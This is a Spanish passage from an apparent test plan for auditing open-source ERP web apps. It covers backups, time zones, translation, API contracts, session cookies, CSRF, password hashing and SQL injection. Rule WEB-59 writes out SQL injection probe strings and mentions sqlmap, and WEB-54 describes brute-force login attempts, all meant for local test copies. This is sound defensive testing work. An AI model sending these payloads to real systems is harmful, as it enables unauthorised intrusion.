- Prueba sola: la ficha o el README nombran el comando (`bench backup`, `pg_dump`, respaldo de Odoo por `/web/database/backup`, módulo de Dolibarr, `invoke backup` de InvenTree); el comando termina y genera un archivo no vacío.
- Herramienta: arnés.
- Base: Best Practices `documentation_basics`; docs de Frappe e InvenTree.
- Estado: **Hoy** (detección) / **Infra** (ejecución).

**WEB-43 · El respaldo se restaura en una instalación nueva y todo cuadra.**
- Por qué: un respaldo que nunca se restauró no es un respaldo.
- Prueba sola: siembra datos y adjuntos → respaldo → instalación limpia → restaurar → comparar conteos, saldos, numeración y que los adjuntos se descarguen.
- Herramienta: arnés + adaptador.
- Base: práctica de InvenTree (`test-db`) y Twenty (actualización con datos sembrados).
- Estado: **Hoy** con la app encendida (respaldo con el comando de la app o de su base, instalación limpia, restaurar y comparar; los adjuntos todavía no).

**WEB-44 · El respaldo no queda accesible sin permiso.**
- Por qué: un `.sql` con toda la empresa en una carpeta pública es la peor filtración.
- Prueba sola: después de respaldar, se buscan los archivos generados bajo rutas servidas por la web y se piden sin sesión; las pantallas de respaldo/restauración exigen admin (la de Odoo, además, la contraseña maestra).
- Herramienta: arnés.
- Base: ASVS V13 (configuración) y V14 (protección de datos).
- Estado: **Infra**.

### I. Idioma, zona horaria y formatos

**WEB-45 · Las fechas de negocio respetan la zona horaria de la empresa.**
- Por qué: una venta a las 23:30 en Santiago puede quedar en el día siguiente (UTC) y caer en otro mes contable.
- Prueba sola: se configura zona `America/Santiago` y se crea una venta a las 23:30 locales del último día del mes (con un reloj de mentira, `faketime` o el reloj de la base); el reporte del mes debe incluirla.
- Herramienta: arnés; libfaketime (GPL-2.0, programa aparte) o variable `TZ`.
- Base: date-fns corre pruebas con zonas horarias (`tz_tests.yaml`); ASVS 16.2.2.
- Estado: **Infra**.

**WEB-46 · La traducción al idioma elegido está completa en las pantallas principales.**
- Por qué: la mitad de los botones en inglés hace que la persona se equivoque.
- Prueba sola: con el idioma `es`, Playwright recorre las pantallas principales y busca textos de la lista de cadenas originales sin traducir (comparando con los archivos `.po`/`.json` de la app).
- Herramienta: Playwright; los archivos de traducción de la app.
- Base: ERPNext y Twenty con flujos de traducción en CI (Crowdin); InvenTree `check_translations.yaml`.
- Estado: **Infra** (comparar archivos `.po`: **Hoy**).

**WEB-47 · Números y fechas se muestran con el formato del país.**
- Prueba sola: con `es-CL`, 1234567,5 se muestra «1.234.567,5» y fechas `dd-mm-aaaa`; se comparan contra CLDR.
- Por qué: un punto en vez de coma convierte mil en uno.
- Herramienta: Playwright; datos CLDR (licencia Unicode).
- Base: CLDR.
- Estado: **Infra**.

**WEB-48 · Los textos con acentos y ñ sobreviven a todo el viaje.**
- Prueba sola: se crea «Muñoz Peñaloza & Cía.» y «São Paulo»; se lee por API, se exporta a CSV, se ve en el PDF y en un correo (Mailpit): deben salir iguales.
- Por qué: errores de codificación en facturas y correos dan mala imagen y documentos inválidos.
- Herramienta: arnés + Mailpit (MIT) + `pdftotext`.
- Base: propuesta de Puzel (no encontré una norma específica; es un caso de ASVS 1.x de codificación).
- Estado: **Infra**.

### J. API

**WEB-49 · La API está descrita (OpenAPI o similar).**
- Por qué: sin descripción, nadie puede integrarse (y Puzel no puede probarla bien).
- Prueba sola: existe `openapi.json/yaml` en el repo o servido en `/openapi.json`, `/api/schema`, `/docs`; es válido.
- Herramienta: propia; validador de OpenAPI.
- Base: Invoice Ninja (`openapi/`), Twenty (OpenAPI y GraphQL), Metabase (`api-contracts.yml`); Best Practices `documentation_interface`.
- Estado: **Hoy** (en el repo) / **Infra** (servida).

**WEB-50 · La API no se cae con datos raros.**
- Por qué: un error 500 con datos inesperados suele esconder una inyección o un dato corrupto.
- Prueba sola: Schemathesis contra el OpenAPI, autenticado como usuario normal, con límite de 5 minutos; falta con 500, respuestas que no cumplen su esquema o tiempos > 10 s.
- Herramienta: Schemathesis (MIT).
- Base: ASVS V4 (API); ASVS 2.2.1.
- Estado: **Infra**.

**WEB-51 · Los cambios de la API no rompen a quien ya se integró.**
- Por qué: una tienda conectada al ERP deja de vender si un campo cambia de nombre.
- Prueba sola: se compara el OpenAPI de la versión anterior con el nuevo; falta si hay cambios incompatibles (campo quitado, tipo cambiado, campo obligatorio nuevo) sin subir la versión mayor de la API.
- Herramienta: oasdiff (Apache-2.0); para GraphQL, `graphql-inspector` (MIT).
- Base: Twenty `ci-breaking-changes.yaml` («GraphQL and OpenAPI Breaking Changes Detection»).
- Estado: **Hoy** (si el OpenAPI está en el repo).

**WEB-52 · Las llaves de API se pueden revocar y vencen.**
- Por qué: una llave filtrada sin forma de anularla es acceso eterno.
- Prueba sola: se crea una llave, se usa, se revoca y se vuelve a usar (debe fallar); se verifica que se guarda con hash (no se puede volver a ver).
- Herramienta: arnés + adaptador.
- Base: Odoo (llaves de máximo 3 meses, se ven una sola vez, `revoke()`); regla 170.
- Estado: **Infra**.

**WEB-53 · Las listas vienen por páginas y con límite.**
- Por qué: pedir «todos los clientes» sin límite tumba el servidor y facilita sacar todo.
- Prueba sola: se siembran 2.000 registros; una lista sin parámetros devuelve ≤ un tope razonable (p. ej. 500) e indica cómo seguir; `limit=1000000` se recorta.
- Herramienta: arnés + adaptador.
- Base: ASVS 2.4.1; OWASP API4 (consumo de recursos sin límite).
- Estado: **Infra**.

**WEB-54 · Intentar contraseñas a lo bruto se frena.**
- Prueba sola: 30 ingresos fallidos seguidos a la misma cuenta por la web y por la API; desde algún punto deben frenarse (429, espera o bloqueo) y avisar.
- Por qué: las cuentas de un ERP valen dinero; adivinar contraseñas es el ataque más simple.
- Herramienta: arnés.
- Base: ASVS V6 (autenticación) y 2.4.1; regla del molde en `cuentas.ts`.
- Estado: **Infra**.

### K. Seguridad web (OWASP ASVS)

**WEB-55 · Pasa una revisión pasiva de seguridad sin hallazgos altos.**
- Por qué: cabeceras faltantes, cookies sin `Secure`/`HttpOnly`, versiones del servidor expuestas: se encuentran solas.
- Prueba sola: `zap-baseline` (solo pasivo, contra la app encendida en 127.0.0.1) con sesión; falta con alertas de riesgo alto.
- Herramienta: OWASP ZAP (Apache-2.0).
- Base: ASVS V3, V7, V13.
- Estado: **Infra**.

**WEB-56 · Las cookies de sesión son seguras.**
- Prueba sola: la cookie de sesión tiene `HttpOnly`, `SameSite` (Lax o Strict) y `Secure` cuando se sirve por HTTPS; la sesión cambia al iniciar sesión y deja de valer al salir.
- Por qué: una cookie robable es una cuenta robada.
- Herramienta: arnés.
- Base: ASVS V7 (sesiones); molde: `owasp.ts`.
- Estado: **Infra**.

**WEB-57 · Las acciones que cambian datos están protegidas contra CSRF.**
- Prueba sola: con sesión válida, se manda un POST de cambio desde otro origen (sin token CSRF ni cabecera correcta); debe fallar.
- Por qué: otra página web podría emitir facturas en nombre del usuario.
- Herramienta: arnés.
- Base: ASVS V3 (frontend) y V4.
- Estado: **Infra**.

**WEB-58 · Las contraseñas se guardan bien.**
- Prueba sola: se crea un usuario con contraseña conocida y se lee la base (en la copia de prueba): el valor guardado no es la contraseña ni un hash rápido (MD5/SHA1 sin sal), sino bcrypt/argon2/scrypt/PBKDF2 (por su prefijo `$2b$`, `$argon2id$`, `pbkdf2_sha256$`…).
- Por qué: si se filtra la base, las contraseñas no deben servir.
- Herramienta: arnés (consulta a la base de prueba).
- Base: Best Practices `crypto_password_storage` (MUST); ASVS V11.
- Estado: **Infra**.

**WEB-59 · No hay inyección SQL en filtros y búsquedas.**
- Prueba sola: en buscadores y filtros de la API se mandan valores como `' OR '1'='1`, `1; SELECT pg_sleep(3)`; ni cambian los resultados ni demora la respuesta; además Semgrep busca SQL armado con texto del usuario.
- Por qué: los ERP tienen cientos de filtros y reportes; basta uno mal hecho.
- Herramienta: arnés; Semgrep CE (LGPL-2.1); sqlmap (GPL-2.0, programa aparte) solo en modo básico y contra la copia local.
- Base: ASVS V1 (codificación); reglas Semgrep de ERPNext.
- Estado: **Infra** (análisis estático: **Hoy**).

**WEB-60 · Los pasos de un flujo no se pueden saltar.**
- Por qué: pasar de «cotización» a «despachado» sin «pagado» llamando directo a la API.
- Prueba sola: el adaptador conoce el orden de estados (borrador → enviado → pagado…); se intenta saltar cada paso por la API.
- Herramienta: arnés + adaptador.
- Base: ASVS 2.3.1; `docstatus` de Frappe.
- Estado: **Infra**.

**Total: 60 reglas** (≈7 **Hoy** o parcialmente Hoy; el resto **Infra**, porque necesitan encender la app ajena).
Desde el 2026-12-21, 14 de ellas se miden también **con la app encendida** (WEB-01, 02, 05, 06, 07, 08, 10, 11, 13, 15, 20,
21, 29 y 43) en Dolibarr, InvenTree, Odoo, Twenty y ERPNext: ver [INFORME.md](INFORME.md#web-empresarial-con-la-app-encendida).

## 5. Qué infraestructura le falta a Puzel

| Pieza | Qué es | Esfuerzo |
|---|---|---|
| Ficha de arranque (compartida con universales) | Con las recetas de §3: compose, Django, Frappe, Odoo, Laravel, PHP con instalador, Rails, Java. | 5–7 días (las recetas de ERP son lo más trabajoso) |
| Docker/Podman encerrado | Contenedores sin red hacia afuera salvo los servicios de mentira, con nombre de proyecto propio (para limpiar **solo** lo de Puzel, como pide la memoria del proyecto). Ojo con el disco de WSL: imágenes de ERP pesan 1–3 GB. | 4–6 días |
| Adaptadores | Formato de adaptador + adaptadores escritos a mano para 4 apps de referencia (ERPNext, Odoo, Dolibarr, InvenTree) y uno para Twenty/EspoCRM. Después, la IA barata propone adaptadores nuevos y las reglas los validan (un adaptador que no sabe una acción → «no se pudo»). | 2–3 semanas |
| Navegador | Playwright ya se usa en el studio (`smoke.ts`); falta el arnés de reglas por navegador. | 3–4 días |
| Herramientas | Schemathesis, ZAP (Java, pesado), oasdiff, Mailpit, `pdftotext`, libfaketime. | 2–3 días |
| Reloj de mentira | Para WEB-45 y cierres de mes: `TZ`, `faketime` o fecha del contenedor. | 1–2 días |

Total: **5 a 7 semanas** para el perfil completo; las primeras 10 reglas, ~3 semanas (dependen de la ficha y de un adaptador).

## 6. Las 10 primeras que implementaría, en orden

1. **WEB-25 (dinero no en coma flotante)** — estática, sin encender nada; detecta una causa raíz de descuadres.
2. **WEB-51 (cambios incompatibles de API con oasdiff)** — estática si el OpenAPI está en el repo; la usan Twenty.
3. **WEB-01 + WEB-02 (enciende sola, primer admin sin pantalla)** — sin esto no corre nada más; es la ficha de arranque.
4. **WEB-06 (sin sesión no se ve nada)** — solo necesita la lista de rutas; es el error más caro.
5. **WEB-08 (registro ajeno por id)** — con un adaptador mínimo (crear y leer un registro como dos usuarios) ya funciona en todos los ERP.
6. **WEB-10 (multiempresa)** — mismo adaptador; error gravísimo y frecuente al adaptar ERPs.
7. **WEB-20 (documento emitido no se borra)** — reutiliza la lógica de la regla 175; es el invariante legal número uno.
8. **WEB-21 (numeración en paralelo)** — el caso típico que rompe la IA al «simplificar» la numeración.
9. **WEB-29 (stock no negativo, con paralelo)** — reutiliza la regla 123; ERPNext da el ejemplo exacto.
10. **WEB-43 (respaldo que se restaura)** — prueba la red de seguridad de todo lo demás.

Para validar el perfil (plan §8, verificación): correr estas 10 en ERPNext, Odoo, InvenTree y Dolibarr sin cambios
(deberían salir bien) y luego con fallas plantadas (quitar el chequeo de `docstatus`, poner `allow_negative_stock`,
cambiar `no_gap` por `standard`) para comprobar que se detectan.

## Lo que no encontré o queda por confirmar
- La licencia exacta de Akaunting, Invoice Ninja, Odoo, Twenty y Metabase aparece como NOASSERTION en la API de GitHub; lo escrito arriba sale de sus archivos LICENSE conocidos y **hay que confirmarlo** antes de decidir (como acordamos, se marcan, no se borran).
- No verifiqué en código las «Security Groups» de SuiteCRM ni los permisos por campo de Metabase; están en su documentación.
- El umbral de paginación (500) y de tiempos son propuestas de Puzel, no de una norma.
